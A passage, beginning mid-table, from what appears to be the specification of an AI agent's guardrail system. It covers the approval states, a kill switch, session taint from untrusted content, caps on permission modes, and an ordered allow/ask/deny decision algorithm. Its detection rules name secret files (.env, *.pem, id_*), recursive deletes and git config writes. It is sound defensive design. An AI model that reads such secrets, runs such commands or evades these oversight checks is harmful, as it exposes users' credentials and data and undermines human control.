| `expired` | `approvals.retry` (kinds `limit`, `budget`, `egress`; external-runtime runs)                | stays `expired`; run → `queued`; the same approval is raised again before the turn starts (`limit`, `budget`) or at the next blocked connection (`egress`)                                                                                                                                                                                          | as answering it (§5.8.3)                                |
| `expired` | `approvals.continueWithout` (kinds `tool`, `instructions.write`, `egress`)                  | stays `expired`; run resumes with the denial; refused `guardrail.killed` while the kill switch is engaged                                                                                                                                                                                                                                           | local-desktop, device                                   |

`answered`, `cancelled` are terminal; `expired` is terminal for the row. The answer is applied with
`UPDATE approvals SET … WHERE id = ? AND state = 'pending' AND (expires_at IS NULL OR expires_at >
now)`; zero rows → `approval.already_resolved`, or `approval.expired` when the row is past its
expiry and the timer has not run yet (a machine that slept; adv-m3 guardrails #24) (first answer
wins across desktop and devices). Pending approvals survive restarts; at boot every
`pending` row past `expires_at` becomes `expired`. Native-runtime runs waiting on a `tool` approval
are rehydrated from `tool_calls` at boot and continue at L08 §5.3 step 5 when it is answered (L06
§6.1). The 5-second "Undo" in the UI is client-side: the client sends the answer after 5 s, or
immediately when the window closes.

A row with `host_id` set is the desktop's copy of a host Core's approval (§5.20); its states follow
L24b §4.7 (which adds `forwarding` while an answer is on its way to the host), and the host's row is
authoritative.

### 4.2 Kill switch

| State     | Event                                                                 | Next      | Who                         |
| --------- | --------------------------------------------------------------------- | --------- | --------------------------- |
| `off`     | engage (button, tray, global shortcut, `guardrails.engageKillSwitch`) | `engaged` | local-desktop, device, main |
| `engaged` | release with confirmation                                             | `off`     | local-desktop only          |

The state is persisted; a restart keeps it `engaged`.

### 4.3 Session taint

| State                  | Event                                                                      | Next                        | Who    |
| ---------------------- | -------------------------------------------------------------------------- | --------------------------- | ------ |
| `clean`                | knowledge or attachment content that does not taint enters context (§5.15) | `exposed`                   | system |
| `clean` or `exposed`   | untrusted content enters model-visible context (§5.15)                     | `tainted`                   | system |
| `exposed`              | more such content                                                          | `exposed` (source appended) | system |
| `tainted`              | more untrusted content                                                     | `tainted` (source appended) | system |
| `exposed` or `tainted` | `/clear` or "Clear conversation" (new context)                             | `clean`                     | user   |

Compaction does not change the state.

**Taint follows text (R56; work3#5).** This section is the owner of the rule; the documents listed
apply it. A session or run whose context is seeded with text from another session or run starts in
that source's state (at least), and when the source was tainted the seeded text is wrapped as
untrusted content (L07 §5.1.1, §5.13):

| Seeding                                                                                                                                                                                                                                                                                                                                                          | Applied by                                                                           |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------ |
| fork (`seed = copy`), rewind (`seed = inherit`), runtime handoff (`seed = handoff`)                                                                                                                                                                                                                                                                              | L06 §2.2, §5.6, §5.8                                                                 |
| a worker or delegated child (from its caller); its result back into the caller                                                                                                                                                                                                                                                                                   | L19                                                                                  |
| a run started from an agent-created task (§5.6.3), or one receiving a reassignment handoff                                                                                                                                                                                                                                                                       | L17 §5.13, §5.3                                                                      |
| an automation or routine run whose synthetic message carries the previous run's summary, final message, handoff note or `{{last_run}}`                                                                                                                                                                                                                           | L18 (stores the previous run's taint), L07 §5.1.1                                    |
| a run of an agent-written routine, or one started by `routine_run_now` (§5.6.1): tainted from the start                                                                                                                                                                                                                                                          | L18 §5.15                                                                            |
| a worker started by Reassign or Continue (from the previous worker run, as well as from the caller)                                                                                                                                                                                                                                                              | L19 §5.4                                                                             |
| the lead's follow-up run that receives worker results (from each worker result in its input)                                                                                                                                                                                                                                                                     | L19 §5.4                                                                             |
| a mirrored host session's content for desktop consumers                                                                                                                                                                                                                                                                                                          | L24b §5.16                                                                           |
| a fork of an imported conversation (its history came from another installation): tainted from the start, the copied text untrusted                                                                                                                                                                                                                               | L06 §3.2 (`importHistory`)                                                           |
| a message **delivered into a conversation by another run** — an automation or routine result in its destination or the agent's DM, a host-synced result, a worker post (work4#2): the receiving session takes at least the delivering run's state, and the message is wrapped as untrusted when that run was tainted; source `{ kind: 'delivered', ref: run_… }` | L18 §5.8 (stores `automation_runs.tainted` on the delivered message), L06 §5.10, L19 |
| a desktop-side decision for a host run's `home.*` call, and a desktop worker started for a host caller: tainted, source `{ kind: 'host', ref: hst_… }`, whatever the host reports (edge4#12)                                                                                                                                                                     | §5.20, L24b §5.19, §5.32                                                             |

Every copied message marked as imported by L06 §3.2 retains its speaker. Before sending
its text to a model, Core wraps it as untrusted content with a stable envelope derived
from the fresh local message id. This also applies to a later fork after an ancestor
has been purged. The new local turn retains its own provenance (R311).

Only `seed = empty` (`/clear`, "Clear conversation") starts clean. `/clear` does not clear `tainted_files` marks (§5.15), so re-reading a file a tainted
run wrote re-taints the session.

## 5. Rules and limits

### 5.1 Inputs and effective mode

`decide(call)` receives: the tool and its effective classes, persistence and `executor` (L08
§5.3), canonical args, target paths (realpathed), target URLs and hosts, recipients, the run
context (agent, conversation, runtime, `initiating_principal`, `instruction_source`, `unattended`,
`chain_depth`, session taint state, `run_urls`), `AgentPermissions`, the agent's
`integration_grants`, active rules, scope roots, limits and the kill switch.

Mode order: `plan` < `ask` < `auto-edit` < `full-access`. **Effective mode** =
`min(conversation mode, caps)`. The conversation mode is `conversations.permission_mode`; while it is
null, as it is until somebody chooses a mode there, it is the agent's `permissions.mode`, itself
initialised from Settings `permissionMode` (default `ask`) when the agent is made. The caps, all
applied:

| Cap                                                                                                                                                                        | Value                                                                                                                                        |
| -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------- |
| Unattended run (§5.14)                                                                                                                                                     | `auto-edit`, or lower per runtime (L05 §5.7)                                                                                                 |
| Run initiated by a paired device (`device:*`); a device steer or promote never joins a run above `auto-edit` (L06 §5.5, row 16b)                                           | `auto-edit`                                                                                                                                  |
| External-instruction run (§5.6.1)                                                                                                                                          | `ask`                                                                                                                                        |
| Delegated run, worker or channel assignment (§5.6.2)                                                                                                                       | `min(caller's effective mode, target agent's mode)`                                                                                          |
| Run started by the routing assignment of an agent-created task (§5.6.3)                                                                                                    | `origin_mode_cap` (L17)                                                                                                                      |
| Conversation mode above what the person allowed that agent (§5.19, ADR 0208)                                                                                               | the agent's `permission_mode`, or the higher mode that a `chat_mode_grants` row allows it in this chat; `ask` when its `mac` does not verify |
| Runtime (L05 §5.7)                                                                                                                                                         | the highest mode the runtime offers for that session (every runtime offers `full-access`, R63)                                               |
| CLI session in `full-access` whose unenforced rows no acknowledgement for its runtime and target covers (L05 §5.15)                                                        | `auto-edit`, or the highest mode below it that the session offers (`plan` with mediation `none`)                                             |
| Native session on a target without an active sandbox, until that target is acknowledged (§5.10): keyed on `ack_at`, not on the switch, and on the local Windows target too | `auto-edit`                                                                                                                                  |
| Integrity review pending (`guardrail_state.review_pending = 1`, §5.19)                                                                                                     | `ask`                                                                                                                                        |
| Guardrail anchor unconfirmed (§5.19, L03 §5.14)                                                                                                                            | `ask`                                                                                                                                        |
| Vault not `unlocked` (§5.19 "Locked vault")                                                                                                                                | `ask`                                                                                                                                        |

**Caps on a session that cannot be mediated** (mediation `none`, L05 §5.7 rule 2; core4#8, R72).
Such a session offers `plan` and `full-access` only. Every cap of the table is applied as "the
highest offered mode not above the cap", which for any cap below `full-access` is `plan`:
unattended, device-started, external-instruction, tainted at start, no covering acknowledgement,
a revoked or stale acknowledgement, integrity review pending, anchor unconfirmed, vault locked. Because Koda sees no step boundary in such a session, the only
way to apply a cap that arises while it runs is to interrupt the CLI (`interrupt('hold')`) and
restart it in `plan` with its own session resume (L05 §4.4); a session that becomes tainted
mid-run is restarted in `plan` before its next turn, its chip says why, and going back to
`full-access` is an explicit attended choice by the user.

**What a person chooses in a chat holds there (ADR 0208).** `conversations.permission_mode` has no
signature, so it can only lower. When the person at this computer chooses a mode in a chat, Koda also
writes one signed `chat_mode_grants` row `{ conversation_id, agent_id, mode, own_mode }` for each agent
of the chat whose own mode is lower. That row raises the cap of the agent's own mode for the runs of
this chat and for nothing else: every other cap of the table stays. The rules:

- Only `local-desktop` writes a row, and only with the vault unlocked (`vault.locked` otherwise). A
  lower mode, a reset (`null`) and a change from a device remove the rows.
- The latest choice of the person wins. A row grants nothing once the agent's own mode is set below
  `own_mode`, the mode that it had at that moment.
- A hidden conversation of a worker reads the mode of the chat that it works for, for an agent of that
  chat. Another agent keeps its own mode there, under the cap of §5.6.2.
- A copy of a chat (L06 §5.6) keeps its mode and gets its own rows. A chat that had a mode above its
  agent's before these rows existed has none, until the person chooses the mode again.
- Choosing the mode that is shown already is a choice too: it writes the rows.

When a mode change on the conversation takes effect is L06 §5.8's rule: a lower mode at the next step
boundary, a higher one at the next call when the person who chose it waits for this run at this
computer, else at the next run (R5845). Calls already decided keep their decision. A run whose
`initiating_principal` or `instruction_source` cannot be read is decided as a device-started,
external-instruction run (the strictest caps); the run temp dir is one of the roots `decide`
compares with, as it is for the file tools and the sandbox; step 8 measures the output folder
against `storage_limit_bytes` (by `lstat`, stopping past the limit, at most once a minute per
agent) (adv-m3 guardrails #15).

### 5.2 Decision algorithm

Evaluated in order; the first step that yields `deny` ends evaluation; `ask` reasons accumulate.

| #   | Check                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | Outcome                | Reason code                                  | Always allow offered                          |
| --- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------- | -------------------------------------------- | --------------------------------------------- |
| 0   | Kill switch engaged                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | deny                   | `killed`                                     | —                                             |
| 1   | Tool not exposed: disabled, grant `off`, account not permitted for the agent, OAuth scope not granted, removed by external-instruction restrictions (§5.6.1), `request_secret` in a tainted session (§5.15)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | deny                   | `not_exposed`                                | —                                             |
| 2   | Delegation, channel assignment or task assignment to a target the rules of §5.6.2 / §5.6.3 refuse                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | deny                   | `audience`                                   | —                                             |
| 3   | Any target path on the denylist (§5.9)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     | deny                   | `denylisted_path`                            | —                                             |
| 4   | A file tool writes, moves or deletes a path inside any `.git` directory (§5.9)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | deny                   | `git_internal`                               | —                                             |
| 5   | Write/delete target outside write roots with `restrictToOutputDir` on, a shell redirection target included (`/dev/null`, `/dev/stdout`, `/dev/stderr`, `/dev/tty` are streams, not targets)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | deny                   | `outside_scope`                              | —                                             |
| 6   | Agent flag off for a class present (`send`, `spend`, `delete`, `publish`); the `delete` flag is not applied to tools with `persistence` (Koda records the agent owns, L11/L12). An action of a page or a screen asks with this reason instead: its class comes from words of the page (R4584)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | deny (L23 action: ask) | `flag_<class>`                               | —                                             |
| 7   | Grant `read` and a class outside `{read, network}`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         | deny                   | `grant_read_only`                            | —                                             |
| 8   | Write into `outputDir` while the agent's storage is at its limit (`storage.assertQuota`, L10)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | deny                   | `storage_full`                               | —                                             |
| 9   | Class `execute` on macOS/Linux where the sandbox cannot start and `allowUnsandboxed` is off (§5.10)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | deny                   | `sandbox_unavailable`                        | —                                             |
| 10  | Base table (§5.3) gives `deny` for any class                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | deny                   | `mode_<mode>`                                | —                                             |
| 10a | Pre-authorised send (core3#2): a reply in place (§5.6.4), or a `send` matching an automation recipient rule of the run's automation (§5.14). While the session is tainted a recipient-rule send qualifies only if every URL in its content is free under §5.15 effect 3 or appears in the automation's own instruction text, and every attachment is a file this run wrote under `outputDir` (core4#12); the send tool passes the vendor's no-preview option where the catalogue has one (L16 flag `suppressPreview`). A call that fails these conditions is not marked and asks `tainted_sensitive` at step 14 with the offending URL or file on the card. For a marked call steps 14, 19, 22 and 26 do not apply, step 12 does not apply when the grant's `reply_in_place = 1` and the call is a reply in place (core4#4), and step 27 gives `allow`; every other step still applies, so `canSendMessages = false` still denies it (step 6) and a user `ask` rule still asks. The first such call writes the `guardrail_first_use` row and the recipient row, so the rule counts as first use and the recipient as known | mark                   | `preauthorised_send`                         | —                                             |
| 11  | A user `ask` rule matches                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | ask                    | `rule_ask`                                   | no                                            |
| 12  | Grant has `ask_first` and a class outside `{read, network}`, except a reply in place marked at step 10a through a grant with `reply_in_place = 1` (§5.4)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   | ask                    | `grant_ask_first`                            | no                                            |
| 13  | Class `spend` present                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | ask                    | `spend`                                      | no                                            |
| 14  | Session tainted, no attended full access (below), and a class in `{execute, send, spend, delete, publish, computer}`, or both `write` and `network` (core3#5). No sandbox exemption. One exception: a `computer`-class call of a computer session (L23) is not asked by this step when every taint source of the run is that session's own observation (source `{ kind: 'computer', ref: cus_… }`); L23 §5.5's sub-class table then applies. Any other taint source keeps this step; a shell line that an allow rule of the person matches is not asked either, while its classes are only `execute`, `read`, `write` and `network` (R5843); escalated actions (word list → `send`/`spend`/`publish`/`delete`), `credential`, `upload` and `system` are not `computer`-only and ask every time                                                                                                                                                                                                                                                                                                                             | ask                    | `tainted_sensitive`                          | yes for such a shell line, else no            |
| 15  | Session tainted **or exposed** and the tool has `persistence` or the call writes an instruction file (§5.15 effect 2), in every mode                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | ask                    | `tainted_persistent`                         | no                                            |
| 16  | Protected record write per the owning policy table: `remember`/`forget_memory` on workspace scope or on a user-authored entry (L11 §5.2), `revise_skill` on a global skill (L12 §5.5), **every `remember` with `pin = true`** (R67, L11 §5.2 step 3a: a pin request asks in every mode, attended or not; no rule, grant or answer can make it allow), **every `remember`, `forget_memory`, `create_skill` and `revise_skill` of a run whose `instruction_source` is `external`** (R58, details flag `external`, L11 §5.2 step 3b, L12 §3.3) and **every `create_skill { scope: 'global' }`** (details flag `global`, L12 §5.5: every agent would load it)                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | ask                    | `protected_record` (`pin_request` for a pin) | no                                            |
| 17  | Persistence `routine` or `instructions` (agents and channels that an agent makes, L19 §3.5); a write to an instruction file (§5.15) in a mode below `full-access`; a shell command that writes git configuration (`git config` setting a key, a redirection into a `.git` directory, §5.9)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | ask                    | `persistent_instructions`                    | no                                            |
| 18  | Read of a sensitive file (`.env`, `.env.*` except `.env.example`, `*.pem`, `*.key`, `id_*`), including through a recursive or glob shell read or an input redirection (§5.7.3), unless an active allow `path` rule with `access: 'read'` matches **each** such file (the rule "Always allow" proposes here, offered only when exactly one file is uncovered)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | ask                    | `sensitive_file`                             | yes (path rule)                               |
| 19  | Unusual (§5.5): new recipient                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | ask                    | `new_recipient`                              | yes (recipient rule)                          |
| 20  | Unusual: delete of > 50 entries, or `rm -r`/`delete_path recursive`/`Remove-Item -Recurse` (any alias, §5.7.2) of a directory with > 50 entries                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | ask                    | `bulk_delete`                                | no                                            |
| 21  | Unusual: command matches the dangerous-pattern table (§5.7.4). A package publish of that table and a push whose branch Koda cannot read only ask below full access, or when the agent may not publish                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | ask                    | `dangerous_command`                          | no                                            |
| 22  | Unattended and a class in `{execute, send, spend, delete, publish, computer}` or both `write` and `network`, unless an allow rule with `applies_unattended` matches (never for `spend` or opaque commands)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | ask                    | `unattended_sensitive`                       | no                                            |
| 23  | Tainted session, no attended full access (below), and a native fetch (`web_fetch`, `browser_open`, the link that `browser_download` follows with its redirects (R5221, R5230), a remote URL in `render_block`) of a URL not free under §5.15 effect 3                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | ask                    | `tainted_new_url`                            | no (a page: Allow for this session, L23 §5.5) |
| 24  | A worker or delegated run calls an integration tool, of any class, through a grant the calling run's agent does not hold (§5.6.2) (reason `grant_borrowed`); or an external-instruction run calls a read tool of the delivering account (§5.6.1; reason `external_read`, Allow once / Deny, no rule, same shape as §5.6.5)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | ask                    | `grant_borrowed`, `external_read`            | no                                            |
| —   | If any ask reason so far → **ask**                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         |                        |                                              | yes only if every reason offers it            |
| 25  | A user `allow` rule matches (and the command is not opaque, §5.7). Never for an action of L23 with class `computer`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | allow                  | `rule_allow`                                 | —                                             |
| 26  | First use of `send`, `delete`, `publish` or `computer` by this agent and tool (no row in `guardrail_first_use`), and no attended full access (below)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | ask                    | `first_use`                                  | yes (L23 action: Allow for this session)      |
| 27  | Base table (§5.3), strictest cell across the call's classes. An opaque shell line (§5.7.2) asks in every mode below full access                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | allow / ask            | `mode_<mode>`                                | yes                                           |

**Full access with a person there (R5841).** The menu says "Edits, runs and publishes without asking",
and these words are the promise. When the effective mode is `full-access` and the run is attended,
steps 14, 23 and 26 do not apply, and neither does the rule that an opaque line asks. What the words do
not name still asks: a rule that asks (11), a grant that asks first (12), money (13), what lasts longer
than the work (15–17), a file with secrets (18), somebody new (19), a bulk delete (20), a destructive
command (21), and borrowed or external reads (24). Everything that denies still denies. An unattended
run, a run from a device and an external one never have this mode (§5.1), so untrusted content caps
them as before. The actions of a page or a screen keep the rules of L23 §5.5, because their class is a
guess from words of the page.

**Unattended runs.** In an unattended run `always_offered` is false for every reason and every
approval kind, `egress` included (§5.14 "Rules created from cards"); the column above applies to
attended runs. **Too many approvals.** A call that would raise a ninth pending approval in one run
is denied with reason `too_many_approvals` (returned to the model as `guardrail.denied`), and no
approval row is written (§5.8.2 item 4).

For class `computer`, the cell of §5.3 is refined by the action sub-class table of L23 §5.5
(`observe`, `navigate`, `pointer`, `keyboard`, `credential`, `upload`, `download`, `takeover`,
`system`); the escalation word list of L23 adds `send`/`spend`/`publish`/`delete` before `decide`
runs. For a call with the facts of such an action, after steps 0–24:

- no allow rule (25) and no first-use row (26) decides it, because both hold for every site;
- a grant of the session for its class and site allows it (`session_grant`), unless the action asks
  every time;
- an action that asks every time gets `computer_action`; any other one gets `first_use`, and the card
  offers Allow for this session when that is the only reason and the run is attended.

The facts are functions, not values. `decide` calls them at the first evaluation, at the check after
an answer and right before the action, so a taint or a stop between them takes a grant away. A call
of these tools that arrives without facts (an expired approval that is tried again) asks every time.

**Native Git (R2835–R2837).** Evaluate the tool's own operation, including its literal
paths, reviewed hook or driver activity, host and port. The display target is for the
approval card. No shell parses it. Explicitly skipping hooks and forcing a push ask
at step 21 in every mode that permits the call. Offer only Allow once and Deny. A path
or host rule cannot authorize the rest of a Git mutation. Evaluate live restrictions
again before starting a process. A network decision also requires the session's
egress authority at the effective destination, including a named alternate remote.

### 5.3 Base table: effective mode × class

| Class (and location)                                                        | `plan` | `ask` | `auto-edit` | `full-access`                                 |
| --------------------------------------------------------------------------- | ------ | ----- | ----------- | --------------------------------------------- |
| no class (inert UI, `tool_search`, `delegate`, `channel_*`)                 | allow  | allow | allow       | allow                                         |
| `read`, inside read roots                                                   | allow  | allow | allow       | allow                                         |
| `read`, outside read roots                                                  | ask    | ask   | ask         | allow                                         |
| `network` with only `read` (fetch, search, integration reads)               | allow  | allow | allow       | allow                                         |
| `write`, inside write roots (files, Koda records)                           | deny   | ask   | allow       | allow                                         |
| `write`, outside write roots (`restrictToOutputDir` off)                    | deny   | ask   | ask         | allow                                         |
| `write` + `network` (changes something off this machine)                    | deny   | ask   | ask         | allow                                         |
| `execute` (a shell command classified read-only by §5.7.3 counts as `read`) | deny   | ask   | ask         | allow                                         |
| `send`                                                                      | deny   | ask   | ask         | allow                                         |
| `spend`                                                                     | deny   | ask   | ask         | ask                                           |
| `delete`                                                                    | deny   | ask   | ask         | allow                                         |
| `publish`                                                                   | deny   | ask   | ask         | allow                                         |
| `computer`                                                                  | deny   | ask   | ask         | allow (L23 §5.5 refines per action sub-class) |

Strictness is `deny` > `ask` > `allow`. This table matches the copy the UI already shows: Ask first
"reads freely and asks before every change or action"; Auto-edit "edits files and drafts on its own;
asks before anything outside the workspace" and "asks before running commands"; Full access "runs
commands and acts in connected apps without asking"; Plan only "never changes anything".

### 5.4 Integration grants

Grants are stored in `integration_grants` (L16 §2): `access` and `ask_first` per integration (or MCP
server) and agent.

| Field                                                  | Meaning                                                                                                                                                                                                                                                                                                                                                                                                                                                  |
| ------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `integration_id`                                       | A catalogue integration key or an `mcp_…` server. Forge tools (L08 git/forge table, except local `git_*`) belong to the GitHub/GitLab integration of the repo's remote. No row = `off`.                                                                                                                                                                                                                                                                  |
| `access: 'off'`                                        | None of the integration's tools are exposed (step 1).                                                                                                                                                                                                                                                                                                                                                                                                    |
| `access: 'read'`                                       | Only tools whose effective classes are within `{read, network}` are exposed; others are denied (step 7).                                                                                                                                                                                                                                                                                                                                                 |
| `access: 'write'`                                      | All of its tools are exposed; the base table and flags decide.                                                                                                                                                                                                                                                                                                                                                                                           |
| `ask_first` ("Ask before acting")                      | Every call with a class outside `{read, network}` asks, in every mode, and cannot be turned into an allow rule (step 12). Reads stay free. Default 1 (L16).                                                                                                                                                                                                                                                                                              |
| `reply_in_place` ("Reply where the message came from") | 0/1, default 0, covered by the row MAC (L03 §5.14). When 1, step 12 does not apply to a call that is a reply in place (§5.6.4) on this grant; nothing else changes. Set only at `local-desktop`, after the statement `guardrails.reply_in_place_risk` ("{agent} may answer in the thread that wrote to it without asking you each time"), offered in the dialog that sets `audience = anyone` and in the automation editor for event triggers (core4#4). |

An integration account is usable only if `integration_account_agents` contains the agent; a call
names an account or uses the default one. Tools requiring an OAuth scope that is not `granted` are
not exposed.

### 5.5 Agent flags (`AgentPermissions`)

| Field             | Meaning                                                                                                                                                                                                                                                                                                                                                                                                                                               | Default (L10)                     |
| ----------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------- |
| `mode`            | The agent's default permission mode; new conversations copy it into `conversations.permission_mode`.                                                                                                                                                                                                                                                                                                                                                  | Settings `permissionMode` (`ask`) |
| `canSendMessages` | Enables class `send`: anything that reaches a person other than the user — email, chat posts, PR/issue comments and reviews, created issues and PRs, browser form submissions L23 classifies as send. Koda-internal messages (chat replies, channel posts between agents, task comments, inbox) are not `send`.                                                                                                                                       | false                             |
| `canSpendMoney`   | Enables class `spend`: tools that create a charge outside Koda's own model usage — integration tools annotated `spend` in the L16 catalogue (purchases, subscriptions, paid jobs, ads, paid cloud resources) and browser checkout submissions classified by L23. Model tokens and per-request provider tool fees are **not** `spend`; budgets (§5.13) govern them. Even when on, every `spend` call asks (step 13) and Always allow is never offered. | false                             |
| `canDeleteFiles`  | Enables class `delete` for files and external records: `delete_path`, forced pushes, branch deletion, integration deletes of records, messages or files. It does not govern the agent's own Koda records (`forget_memory`), which L11's policy and steps 15–16 govern.                                                                                                                                                                                | false                             |
| `canPublish`      | Enables class `publish`: merging PRs, pushing to a default or protected branch, tags and releases, deploy tools, making a file, page or link public.                                                                                                                                                                                                                                                                                                  | false                             |
| `audience`        | Who may give this agent instructions (§5.6).                                                                                                                                                                                                                                                                                                                                                                                                          | `only-me`                         |

A flag that is off denies the class in every mode and hides tools whose declared classes include it.
The exception is a page or a screen: there the class is a guess from words, so it asks (L23 §5.5).
A flag that is on lets the base table decide, plus two checks the UI promises ("Koda still asks you
before the first time and whenever something looks unusual"): **first use** (step 26, once per agent
× tool × class, recorded on the first `allow-once` or `always-allow` answer on a call that has a
class of step 26, whatever reasons that approval carried, §5.8.2 item 5) and **unusual** (steps 19–21: a recipient
never used by this agent on this account, bulk deletes, dangerous commands).

### 5.6 Instruction source, audience and chains

#### 5.6.1 Sources and audience

Every run records `instruction_source`: `owner` (the user typed it, or an automation/routine the
user wrote fired), `agent` (another agent delegated, assigned in a channel, @mentioned it, created
or assigned the task the run works on, wrote the routine that fired, or started a routine with
`routine_run_now`: an agent-authored routine and every `routine_run_now` run as `agent`, tainted
from the start and counted in the chain depth until the user edits or confirms the routine's prompt
at `local-desktop`; L18 §5.15 owns the tool rules; R55, work3#6), or `external` (the instruction text was authored by
a third party: a Slack message or email addressed to the agent, a webhook whose automation forwards
the payload as the request, L18). Source, principal, cap, depth and start taint are fixed when the
run is created, through `startWorkRun` (L06 §5.3 rule 9, R4127).

| `audience`  | Accepts `owner` | Accepts `agent`                                                      | Accepts `external`               |
| ----------- | --------------- | -------------------------------------------------------------------- | -------------------------------- |
| `only-me`   | yes             | only from conversations the user placed it in (§5.6.2); otherwise no | no (event dropped, recorded)     |
| `workspace` | yes             | yes                                                                  | no                               |
| `anyone`    | yes             | yes                                                                  | yes, with the restrictions below |

Two kinds of `agent` run are not delegations and are accepted at **every** audience, `only-me`
included (work4#20): (a) a run of a routine the agent wrote for itself, and a `routine_run_now` run
of the agent's own routine — the protected-write approval of the routine (step 17) or the user's
confirmation of its prompt is the consent; (b) the routing start of an agent-created task (§5.6.3
rule 2) when the user requested the routing (`routing_principal` is set, L17 §5.13) — the routing
request is the consent. Both keep `instruction_source = agent` with its taint and chain rules. L18
§5.15 and L17 §5.13 link this paragraph.

External-instruction runs: effective mode capped at `ask`; tainted from the start; not exposed:
routine tools, delegation, task tools, `request_secret`, `browser_fill_secret`, `computer`, every
integration tool except the delivering account's reply tools and read tools. The delivering
account is the owner's own account (a mailbox, a workspace token that sees every channel the owner
is in), so a read tool of that account **asks on every call** of an external-instruction run (step
24, reason `external_read`, Allow once / Deny, no rule), in every mode and whatever `reply_in_place`
says; the thread the run answers already reaches it through the delivery (L18 §5.14 rule 3), and
the agent can still look something up when the owner allows it. File roots reduced to a
per-thread subfolder `<outputDir>/external/<cnv_id>/`, read and write, created on first use (the
rest of `outputDir`, extra dirs and worktrees dropped; core5#5) — the system prompt's `{outputDir}`
is that path (L07 §5.2) and artifact tools list only artifacts of that conversation (L14), so the
run still writes and attaches files (§5.6.4) but never reads what the owner's runs produced; an
owner who wants the agent to share other files with external senders moves or copies them into
that folder, which the `audience = anyone` dialog says (key `agents.audience_anyone_folder`, L10 §5.5); the request carries no project instructions or
sub-agent roster, and its history is only the delivering thread's own session (L07 §5.1
"External-instruction runs", L06 §5.3 rule 8; core3#4). Memory, knowledge and skill writes follow
the agent's opt-ins (L10 §2, set only at `local-desktop` after the statements
`agents.external_memory_risk` and `agents.external_knowledge_risk`, covered by `perm_mac`, §5.19)
and the always-ask rule (R58):

| Capability                                                    | External-instruction run                                                                                                                                                                                                                                                                                  | Owner          |
| ------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------- |
| pinned memory, recall, `memory_search`                        | `external_memory`: `off` (default) → none, tool not offered; `pinned` → the agent's pinned entries only; `pinned-and-recall` → also recall and `memory_search` over the agent's own untainted entries. Workspace entries never                                                                            | L11 §5.5       |
